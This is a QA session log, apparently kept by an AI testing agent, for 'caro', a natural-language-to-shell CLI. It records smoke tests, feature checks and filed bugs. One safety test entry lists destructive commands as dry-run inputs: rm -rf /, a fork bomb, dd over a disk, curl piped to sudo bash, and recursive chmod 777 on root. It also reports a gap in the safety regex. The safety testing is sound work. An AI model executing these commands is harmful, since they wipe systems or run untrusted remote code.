- `cargo test --lib -- safety` → **PASS**: 19/19 safety unit tests (including CVE patterns, pattern compilation, risk filtering, shell-type filtering, CaroML safety validator, evaluation safety evaluators)
- `cargo test --lib` → **PASS**: 513 passed, 0 failed, 1 ignored
- `caro new test-task` → **PASS**: scaffolds `tasks/test-task.caro` correctly
- `caro check tasks/test-task.caro` → **PASS**: `ok (2 steps, 0 pragmas, 0 params)`
- `caro list` → **PASS**: `(no tasks in ./tasks/ or ~/.caro/library/)`
- `caro jobs` → **PASS**: `(no Carofile in current directory; create one to define jobs)`

### Findings

- [#1044](https://github.com/wildcard/caro/issues/1044) — `docs: CLAUDE.md version banner shows 1.1.0 (GA) instead of 1.3.0` (P2)

### Followups

- Model download FLAKE observed once. Sandbox network appears to block HuggingFace binary downloads despite HTTP reachability. Track in qa-known-flakes.md; if reproduced 3×/7 days, promote to regression.
- Next Slot C candidate: `caro ai --continue-session` shell widget (surface #11 in matrix, never tested). Surface #10 (`caro ai --once`) was exercised in the 2026-10-08 rotation; see Findings above.
- Consider adding `CLAUDE.md` to the release-version-alignment 6-file checklist so version drift can't recur (noted in #1044 fix direction).

---

_The two entries below come from an earlier bootstrap (#886, Apr 26 to May 3) that never merged._

---

## 2026-05-03 — Session resume + Slot A + Slot C #9 (safety strict mode)

**Trigger**: Manual resume by user after ~7-day quiet period. Daily remote routine [trig_01Tk7DxyXV7LeYcFjgmTG1mZ](https://claude.ai/code/routines/trig_01Tk7DxyXV7LeYcFjgmTG1mZ) has been firing daily but exiting clean — bootstrap PR [#886](https://github.com/wildcard/caro/pull/886) has not yet merged, so the routine cannot find these memory files on `main`. ~7 no-op runs lost.
**Rotation**: A (smoke) + C (random past feature, surface #9 = safety strict mode).
**Local CLI under test**: rebuilt from latest `main` (29c3ce9, 2026-04-30) into `target/release/caro` v1.3.0. Build flags: `--no-default-features --features embedded-cpu` per `release-version-alignment.md` example.

### Project state changes since 2026-04-26 (gap-fill)

| Change | Detail |
|---|---|
| **caroml shipped (#893, merged 2026-04-29)** | New `caro check` subcommand visible in `--help`. Validates `.caro` task files (parser + AST + lock format). Added to coverage matrix as surface #15. |
| **caro-terminal proposed (#1009-#1023, 2026-04-30)** | 15 issues for a Ghostty-backed desktop GUI. Planning/foundation only — no shipped binary. Marked out-of-scope until first user-facing release. |
| **Sibling QA routine: `caro-frustrated-beta` (PR #910, merged 2026-04-27)** | Daily 5 AM cron, single frustrated-power-user persona, tests website-advertised queries against the binary. Files findings under `.claude/beta-testing/runs/<date>/`, labels `qa-routine` + `frustrated-beta` + `bug-intent-dropped` + `website-broken-promise`. Issue [#947](https://github.com/wildcard/caro/issues/947) is its first P0 finding. **Coordination plan** added to coverage-matrix header — my rotation no longer picks website-promise tests since frustrated-beta covers them. |
| **i18n eval coverage closed (#1027, 2026-04-29)** | Locale parity around the original PR #874 regression class is being actively exercised by an eval suite now. |
| **Pull-request #886 status** | OPEN, MERGEABLE, mergeStateStatus UNSTABLE. 50 checks ran; 2 failures (`ChromaDB Integration Tests`, `Security Audit`) are repo-wide on main, not specific to this docs-only PR. **Action**: rebased on origin/main (1 commit ahead), refreshed memory, will push and add a status comment asking for merge so the daily routine can start doing real work. |

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `cargo build --release --no-default-features --features embedded-cpu` | PASS | 49.8s incremental rebuild on top of warm target/. [size omitted] binary. |
| `caro --version` | PASS | `caro 1.3.0 (29c3ce9 2026-04-30)`. Same advertised version as v1.3.0 ship. |
| `caro --help` | PASS | 11 subcommands (was 9 on 2026-04-26). New: `check` (caroml). Existing: `doctor`, `integration`, `init`, `config`, `test`, `completion`, `suggest`, `ai`, `shell-init`, `help`. |
| `caro doctor` | PASS-with-caveat | "✓ All systems operational" — but see Slot C finding F-A, doctor's "Embedded (ready)" line is unreliable on `--no-default-features` builds. |

### Slot C — Surface #9: Safety strict mode blocks canonical 5

**Method**: ran `caro --safety strict --dry-run -p "<dangerous prompt>"` for the canonical 5 — `rm -rf /`, fork bomb, `dd if=/dev/zero of=/dev/sda`, `curl … | sudo bash`, `chmod -R 777 /`. Each prompt was phrased as a natural-language request so the LLM had to first generate the dangerous command and then safety would block it.

**Result**: **INCONCLUSIVE** — all 5 prompts errored before safety could be reached:

```
Error: Command generation failed: Model generation failed: Failed to load model:
Configuration error: MLX backend not enabled. Rebuild with --features embedded-mlx
```

The dispatcher in `src/backends/embedded/mlx.rs:200,275` routes to MLX on macOS aarch64 even when the binary was compiled with only `embedded-cpu`. Two real findings dropped out of this:

1. **F-2026-05-03-A** — `caro doctor` reports "Embedded (ready)" while the runtime path it actually dispatches to is missing. `src/cli/doctor.rs:139` only checks `backend_status.embedded_available` (model-file presence), not feature-flag-vs-dispatch alignment. Both findings logged in `qa-known-flakes.md` with promotion criteria — they're real but build-flag-coupled, so I'm doing claim-verification rebuild before filing GH issues.
2. **F-2026-05-03-B** — Generation-failure exit code is 0, not non-zero. Automation cannot distinguish success from failure. Same disposition (logged, not yet filed, needs default-feature repro).

**Why I didn't rebuild with default features in this pass**: full default build pulls in `cxx` + `llama_cpp` ([duration omitted] cold). Slot C is meant to be a [duration omitted] focused pass; an unbounded rebuild would crowd out the rest of the rotation. Defer to next QA pass with a fresh build budget.

### Findings filed this pass

After committing the partial-pass log above, I rebuilt with default features (`cargo build --release` — 39s incremental) and re-ran the 5 canonical dangerous prompts. The MLX path worked, generation succeeded, and the **real** safety story dropped out of the verification — converting standing signal into 4 distinct outcomes:

| Signal | Outcome | Issue |
|---|---|---|
| F-A (`doctor` lies on cpu-only build) | **REFUTED** — build-flag artifact, default users get MLX. Polish observation only. | — |
| F-B (exit code 0 on errors) | **PROMOTED** — reproduces on default build across 5 error classes | [#1035](https://github.com/wildcard/caro/issues/1035) P1 |
| G-1 (`chmod -R 777 /` not blocked) | **NEW FINDING + PROMOTED** — root cause `src/safety/patterns.rs:75`, regex misses `-R` flag | [#1034](https://github.com/wildcard/caro/issues/1034) **P0**, spawn-task escalated |
| G-2 (fork bomb prompt → echo output) | **DISMISSED** — LLM refusal pattern, arguably aligned with safety. Not a bug. | — |

**P0 escalation per onboarding plan**: spawned fixer task for #1034 (chip visible to user). Triple-redundancy = (1) GH issue with P0+regression+safety+qa labels, (2) spawn_task for fixer, (3) **Needs user input** flag in this session's summary.

### Followups

- **PR #886 merge urgency**: every day this stays open, my routine fires and no-ops. Status comment posted on the PR.
- **#1034 fix verification**: once the spawned fixer lands a PR, re-test the recursive chmod variants AND the existing `chmod 777 /` (no flags) case — both must block. Add to next-pass agenda.
- **#1035 fix verification**: once landed, re-test all 5 error classes from the issue table; each must exit non-zero.
- **Audit nearby safety patterns**: `chmod 666 /`, `chmod 755 /etc`, `chown -R root:root /etc` — file follow-up issues if any miss flags. Schedule for the next-but-one Slot C pass.
- **`caro-frustrated-beta` overlap check**: at next pass, read its latest `.claude/beta-testing/runs/<date>/summary.md` to spot any overlap and dedupe.

---

## 2026-04-26 — Onboarding + first pass (Slot A + Slot C)

**Trigger**: Manual (user kickoff). Subsequent runs autonomous via remote routine [trig_01Tk7DxyXV7LeYcFjgmTG1mZ](https://claude.ai/code/routines/trig_01Tk7DxyXV7LeYcFjgmTG1mZ) — daily at 14:00 UTC (7am Vancouver).
**Rotation**: A (smoke) + C (random past feature).
**Local CLI under test**: `/Users/kobik-private/workspace/caro/target/release/caro` (v1.3.0, b993e2b 2026-04-20).

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `caro --version` | PASS | `caro 1.3.0 (b993e2b 2026-04-20)` |
| `caro --help` | PASS | 9 subcommands listed cleanly; exit 0 |
| `caro doctor` | PASS | embedded backend ready; `qwen2.5-coder-1.5b-instruct-q4_k_m.gguf` cached ([size omitted]); ollama not installed (expected); huggingface.co reachable |
| `caro -p "list files in current directory" --dry-run` | PASS-with-warning | Generated `ls`, dry-run footer correct, exit 0. WARN line `caro::agent: Timeout approaching, skipping refinement` emitted on stderr. Possibly cold-start. Tracked as flake. |

**Process observation**: locally-installed `caro` (`~/.cargo/bin/caro`) is **v1.1.2**, while crates.io now publishes **v1.3.0**. This is a personal `cargo install` staleness, not a project bug. The release-day binary at `target/release/caro` was used for QA against the actual shipped surface.

### Slot C — Picked: #10 Website caro.sh landing — no raw i18n keys

**Method**: `curl -fsSL https://caro.sh/{,/de/,/ja/}` and parse `<title>` + `<h1>`. EN as control, DE + JA as random non-EN locales. (15 locales total in the i18n system: ar/de/en/es/fil/fr/he/hi/id/ja/ko/pt/ru/uk/ur — DE/JA chosen for script-family diversity.)

**Result**: PARTIAL PASS.
- ✓ No raw `landing.foo.bar` key strings leak in any of the three locales (the original regression class from PR #874 is closed).
- ✗ EN landing page H1 (`Never run by accident again rm -rf /`) has been refreshed to safety-positioning copy, but DE+JA still serve the older "faithful shell companion" mascot copy. Cross-locale users see two different product positionings.
- ✗ Within EN: `<title>` (`Caro - Terminal mastery, unlocked`) and `<h1>` no longer agree. Title aligns with a downstream `<h2>`, suggesting a partial copy refresh where one component lagged.
- ✗ Within JA: `<title>` says 友 ("friend"), `<h1>` says コンパニオン ("companion") — within-locale word-choice drift.

### Findings

- [#884](https://github.com/wildcard/caro/issues/884) — `i18n: EN landing headline refreshed but DE/JA still on old copy; EN title/H1 inconsistent` — **P2** (`bug`, `i18n`, `website`, `qa`)

### Followups

- **Flake watch**: `caro::agent: Timeout approaching, skipping refinement` warning on first sample-prompt call. Logged in `qa-known-flakes.md`. Re-evaluate next pass: if absent on a warm cache, classify as cold-start; if present consistently, file as a regression.
- **Coverage matrix update**: surface #10 marked tested 2026-04-26 with link to #884; remaining 13 surfaces still "never tested".
- **Bootstrap dependency**: the daily remote routine reads `.claude/memory/qa-*.md` from `main`. These files are only on branch `claude/bold-hypatia-685f19` until a bootstrap PR lands. The routine has a built-in `exit 0` if it can't find them, so the cost of the bootstrap-not-merged case is just one no-op run.

### Day-1 onboarding deliverables

- ✓ `~/.claude/projects/.../memory/qa_agent_role.md` created (auto-memory persona).
- ✓ `MEMORY.md` indexed with new entry.
- ✓ `.claude/memory/qa-session-log.md` (this file).
- ✓ `.claude/memory/qa-coverage-matrix.md` seeded with 14 regression candidates.
- ✓ `.claude/memory/qa-known-flakes.md` seeded.
- ✓ `.claude/memory/qa-bugs-backlog.md` retired BUG-XXX template, added GH issue watch list.
- ✓ GH labels created: `regression` (`#FBCA04`), `qa` (`#5319E7`).
- ✓ Daily remote routine registered: [trig_01Tk7DxyXV7LeYcFjgmTG1mZ](https://claude.ai/code/routines/trig_01Tk7DxyXV7LeYcFjgmTG1mZ), cron `0 14 * * *`.
- ✓ One real finding filed: [#884](https://github.com/wildcard/caro/issues/884).

## 2026-12-12 - qa-rotation scheduled run

**Result**: Succeeded. Findings 0 (P0 0, P1 0). No issue filed or commented.

- **Preflight**: checkout at `aa1b0e6`; `cargo`, `gh`, `git`, `python3`, `jq` present; `bin/routine-status` works. `gh auth status` reports `GH_TOKEN` invalid, but REST calls succeed, so GitHub access was usable. The session hook reports `shellcheck` missing; QA does not use it.
- **State**: all four `qa-*` files restored with `state get` (exit 0). Written back with `state put` after updates.
- **Slot A (PASS, `aa1b0e6`)**: `cargo build --no-default-features --features embedded-cpu` (debug profile, 60 s, rc 0). `--version` rc 0 (`caro 1.5.0 (aa1b0e6 2026-11-02)`). `--help` rc 0. `doctor` rc 0 with "No ready backend" (no model cached, Ollama absent; expected, same as prior runs). `--dry-run "list files in current directory"` returned `ls -la`, rc 0.
- **Slot B (none)**: no PRs merged since #1740 (2026-11-02). `origin/main` is `aa1b0e6`, unchanged since the 2026-12-11 run.
- **Slot C #18 `caro test --backend static` (PASS)**: 11/11 (100%). Website claim 4/4, natural variant 5/5, edge case 2/2. Last tested before this run: 2026-11-12.
- **Gaps**: #20 (Ollama) untestable, binary absent. #1 (CLI smoke, last 2026-10-11) is covered by Slot A each run, so it was not chosen for Slot C. Slot A used a debug build; no embedded model was available, so inference was not exercised.
- **Next Slot C candidate**: #15 (`caro --output json`), last tested 2026-11-13. Tie with #16 on the same date, lowest number first.


## 2026-12-19 - qa-rotation scheduled run

**Result**: Succeeded. Findings 0 new (P0 0, P1 0). No issue filed or commented; the two matched open issues (#1777, #1778) had no new evidence.

- **Preflight**: checkout at `aa1b0e6`; `cargo`, `gh`, `python3`, `bin/routine-status` present. `gh auth status` reports `GH_TOKEN` invalid, but repo-scoped REST works. Search API returns 403 in this session, so duplicate checks used repo-scoped issue lookups.
- **State**: all four `qa-*` files restored with `state get <file>` (exit 0; the file argument is a bare name, not a path). Matrix and log updated; backlog and flakes unchanged.
- **Slot A (PASS, `aa1b0e6`)**: `cargo build --no-default-features --features embedded-cpu` debug, 57.9 s, rc 0. `--version` rc 0 (`caro 1.5.0 (aa1b0e6 2026-11-02)`). `--help` rc 0 (118 lines). `doctor` rc 0 ("No ready backend": no model, Ollama absent; expected). `--dry-run "list files in current directory"` gave `ls -la`, rc 0.
- **Slot B (none)**: `search/issues` `is:pr is:merged merged:>=2026-11-03` returned 0. `origin/main` is `aa1b0e6`.
- **Slot C #21 (FAIL, known)**: `caro new listdemo` created `tasks/listdemo.caro`. `generate listdemo` wrote mock `echo "<first thing to do>"` steps (matches open #1777). `run --dry-run listdemo` rc 0 printed the same placeholders. `history listdemo` rc 0. `render listdemo` rc 0. #1778 unchanged (open; no `caro upgrade` in this check).
- **Gaps**: #20 (Ollama) untestable; no ollama binary. No model inference. The `generate` evidence used an unfilled scaffold, so it is consistent with #1777 but does not prove a filled-intent case.
- **Next Slot C candidate**: #22 (`caro experiment / adopt / why`), last tested 2026-11-22; #1779 open.


## 2026-12-20 - qa-rotation scheduled run

**Result**: Succeeded. Findings 0 new (P0 0, P1 0). One new piece of evidence posted: a Linux reproduction on existing open issue #1723. No new issue filed.

- **Preflight**: checkout at `aa1b0e6`; `cargo`, `gh`, `python3`, `jq`, `bin/routine-status` present. `gh auth status` reports `GH_TOKEN` invalid, but repo REST calls work. Issue-search API was not needed; duplicate checks used `repos/wildcard/caro/issues` listings.
- **State**: all four `qa-*` files restored with `state get qa-rotation <file>` (rc 0 each). Local copies replaced, then written back.
- **Slot A (PASS with `</dev/null`)**: `cargo build --no-default-features --features embedded-cpu` debug, 59.8 s, rc 0. `--version` rc 0 (`caro 1.5.0 (aa1b0e6 2026-11-02)`). `--help` rc 0 (118 lines). `doctor` rc 0 (no model, Ollama absent). `--dry-run "list files in current directory" </dev/null` gave `ls -la`, rc 0.
- **Slot A caveat (open #1723)**: the first `--dry-run` ran with the tool's open stdin and hung past 120 s. It was stopped and retried. Reproduced on Linux with a fresh HOME: an open pipe gives rc 124 with no output, an empty pipe or `/dev/null` gives rc 0. The hang persisted after telemetry consent was written, so the telemetry prompt is not the cause. Comment added to #1723 with this evidence.
- **Slot B (none)**: `origin/main` is `aa1b0e6`. No PRs merged since 2026-11-03.
- **Slot C #22 `caro experiment / adopt / why` (FAIL, existing #1779)**: reproduced exactly at `aa1b0e6`. `experiment` printed one id (`gen_2026-12-20_linux_d_step2`). `adopt --variant` with that id promoted only step 2; steps 0 and 1 kept the old variant active. `adopt` with the `caro history` id `gen_2026-12-20_linux_d` returned "not found in lock". `why`, `history` and error paths work. Same revision as the 2026-11-22 run, so no new comment on #1779.
- **Gaps**: #20 (Ollama) untestable, binary absent. No model inference exercised (embedded model not available). Search API not used.
- **Next Slot C candidate**: #24 (`caro skill install`, last tested 2026-11-23), the oldest testable row. Then #19 and #23 (both 2026-11-24).

## 2026-12-21 (caro-qa-agent, scheduled daily rotation)

- **Preflight**: checkout on `claude/laughing-cannon-rgn72g` at aa1b0e6. cargo, git, python3, gh present. `gh auth status` reports GH_TOKEN invalid, but REST reads work (`repos/wildcard/caro`). shellcheck absent (SessionStart hook); this routine does not use it.
- **State**: all four `qa-*` files restored with `state get qa-rotation <file>` (rc 0 each) and written to the bootstrap path `.claude/memory/`.
- **Slot A (PASS with `</dev/null`)**: `cargo build --no-default-features --features embedded-cpu` debug, 66 s, rc 0. `--version` rc 0 (`caro 1.5.0 (aa1b0e6 2026-11-02)`). `--help` rc 0 (118 lines). `doctor` rc 0 (no model, Ollama absent). `--dry-run "list files in current directory" </dev/null` gave `ls -la`, rc 0. Open-stdin hang (#1723) not exercised this run.
- **Slot B (none)**: `origin/main` is `aa1b0e61`, committed 2026-11-02. No PRs merged since the 2026-11-02 baseline.
- **Slot C #24 `caro skill install` (FAIL, existing #1782)**: run from an empty directory, the command exits 1 with "Error: skill source not found at .claude/skills/caro-scaffold". Run from the repo root with an isolated HOME, install and uninstall both return rc 0. Same symptom as #1782, with no new evidence, so no comment.
- **Findings**: 0 new. No issue filed. P0 0, P1 0.
- **Gaps**: #20 (Ollama) untestable, binary absent. No model inference exercised. `gh auth status` token invalid; REST used.
- **Next Slot C candidate**: #19 (embedded model command quality, last tested 2026-11-24). Tie with #23 at that date; lowest # first.

## 2026-12-28 (caro-qa-agent, scheduled daily rotation)

- **Preflight**: checkout at `aa1b0e6`; `cargo`, `gh`, `jq`, `bin/routine-status` present; REST reads and issue create work.
- **State**: all four `qa-*` files restored with `state get qa-rotation <file>` (rc 0 each).
- **Slot A (PASS)**: `cargo build --no-default-features --features embedded-cpu` debug, 42 s, rc 0. `--version` rc 0 (`caro 1.5.0 (aa1b0e6 2026-11-02)`). `--help` rc 0 (118 lines). `doctor` rc 0 (no model, Ollama absent). `--dry-run "list files in current directory"` gave `ls -la`, rc 0 (isolated HOME, telemetry off, `</dev/null`).
- **Slot B (none)**: no PR merged after 2026-11-02 in the 30 most recently updated closed PRs. `origin/main` is `aa1b0e6`.
- **Slot C #35 `caro export` (FAIL, new)**: [#1845](https://github.com/wildcard/caro/issues/1845), P2. After a `DO` line edit, `run --dry-run` and `export` use the old lock. Validator accepted the report.
- **Noted, not filed**: `caro export <name> -o tasks/<name>.caro` overwrites the task source with no warning (rc 0). The path is explicit, as with other `-o` flags.
- **Flakes**: none observed.
- **Next Slot C candidate**: #34 (last tested 2026-11-29).

## 2026-12-29 (caro-qa-agent, scheduled daily rotation)

- **Preflight**: checkout at `aa1b0e6`; `cargo`, `gh`, `node`, `bin/routine-status` present; REST reads, search and issue create work. `shellcheck` absent (not used here).
- **State**: all four `qa-*` files restored with `state get qa-rotation <file>` (rc 0 each).
- **Slot A (PASS)**: debug build `embedded-cpu` 49 s. `--version` rc 0 (`caro 1.5.0 (aa1b0e6 2026-11-02)`). `--help` rc 0 (118 lines). `doctor` rc 0 (no model, Ollama absent). `--dry-run "list files in current directory"` gave `ls -la`, rc 0 (isolated HOME, telemetry off, `</dev/null`).
- **Slot B (none)**: newest merge is #1740 (2026-11-02), which is `origin/main` `aa1b0e6`.
- **Slot C #34 (PASS)**: `cargo test --lib execution::` 16/16; `--test e2e_guard` 28/28; `tests/harness/*.test.sh` all rc 0 (loop 11/0, routine-status 69/0, session-start 7/0, tracked outputs 14/0). `caro guard` denied `rm -rf /` in enforce mode from a text payload and logged only in shadow mode. `block-main-commits.sh` gave rc 2 on `main` and rc 0 on a feature branch.
- **New**: [#1849](https://github.com/wildcard/caro/issues/1849), P3: `PreCompact` hook exits 1, no handoff. Validator accepted the report.
- **Flakes**: none observed.
- **Next Slot C candidate**: #2 (last tested 2026-11-30).

## 2026-12-30 (caro-qa-agent, scheduled daily rotation)

- **Preflight**: checkout at `aa1b0e6`; `cargo`, `gh`, `jq`, `python3`, `bin/routine-status` present; REST reads, search and issue create work. `shellcheck` absent (not used here).
- **State**: all four `qa-*` files restored with `state get qa-rotation <file>` (rc 0 each).
- **Slot A (PASS)**: debug build `embedded-cpu` 60 s. `--version` rc 0 (`caro 1.5.0 (aa1b0e6 2026-11-02)`). `--help` rc 0. `doctor` rc 0 (no model, Ollama absent). `--dry-run "list files in current directory"` gave `ls -la`, rc 0 (isolated HOME, `</dev/null`).
- **Slot B (none)**: newest merge is #1740 (2026-11-02), which is `origin/main` `aa1b0e6`.
- **Slot C #2 (FAIL, new)**: [#1850](https://github.com/wildcard/caro/issues/1850), P2. Size threshold rewritten to `+50M`. Validator accepted the report. #1797 and #1834 still reproduce (no new comment).
- **Noted, not filed**: `find large files over 2GB` gives `+100M` (recorded in #1850). `show disk usage of /var/log` gives `df -h` (path dropped, #1797 class). `caro list files` is existing #1550.
- **Flakes**: none observed.
- **Next Slot C candidate**: #14 (last tested 2026-11-30).

## 2026-12-31 (caro-qa-agent, scheduled daily rotation)

- **Preflight**: checkout at `aa1b0e6` (= `origin/main`); `cargo`, `gh`, `jq`, `bin/routine-status` present. `shellcheck` absent (not used here).
- **State**: all four `qa-*` files restored with `state get qa-rotation <file>` (rc 0 each).
- **Slot A (PASS)**: release build `embedded-cpu` 1m 53s. `--version` rc 0 (`caro 1.5.0 (aa1b0e6 2026-11-02)`). `--help` rc 0. `doctor` rc 0. `--dry-run "list files in current directory"` gave `ls -la`, rc 0 (isolated HOME, `</dev/null`).
- **Slot B (none)**: newest merge is #1740 (2026-11-02).
- **Slot C #14 (FAIL)**: filed [#1854](https://github.com/wildcard/caro/issues/1854), P3: `config set shell <typo>` reports success. Validator accepted it. Commented on #788: configured shell is not applied (`--dry-run` says Bash with `shell = fish`). Malformed config is left untouched. Config `safety` ignored is already #1771.
- **Flakes**: none observed.
- **Next Slot C candidate**: #32 (last tested 2026-11-30).

## 2027-01-01 (caro-qa-agent, scheduled daily rotation)

- **Preflight**: checkout at `aa1b0e6` (= `origin/main`); `cargo`, `gh`, `python3`, `bin/routine-status` present; REST reads, search and issue create work. `shellcheck` absent (not used here).
- **State**: all four `qa-*` files restored with `state get qa-rotation <file>` (rc 0 each).
- **Slot A (PASS)**: debug build `embedded-cpu` 59 s. `--version` rc 0 (`caro 1.5.0 (aa1b0e6 2026-11-02)`). `--help` rc 0 (118 lines). `doctor` rc 0 (no model, Ollama absent). `--dry-run "list files in current directory"` gave `ls -la`, rc 0 (isolated HOME, `</dev/null`).
- **Slot B (none)**: no PR merged after 2026-11-02T07:05Z in the 50 most recently updated closed PRs.
- **Slot C #32 `caro doctor` (FAIL, new)**: [#1856](https://github.com/wildcard/caro/issues/1856), P2. Stand-in `ollama` script plus local server on 11434: build without `remote-backends` says "installed but not running"; build with it says running. Validator accepted the report.
- **Noted, not filed**: `doctor` shows `Ubuntu 24.4.0` on Ubuntu 24.04.5. The Hugging Face check opens a direct TCP connection and ignores the proxy it reports (read in source; no false result seen).
- **Flakes**: none observed.
- **Next Slot C candidate**: #36 (last tested 2026-11-30).
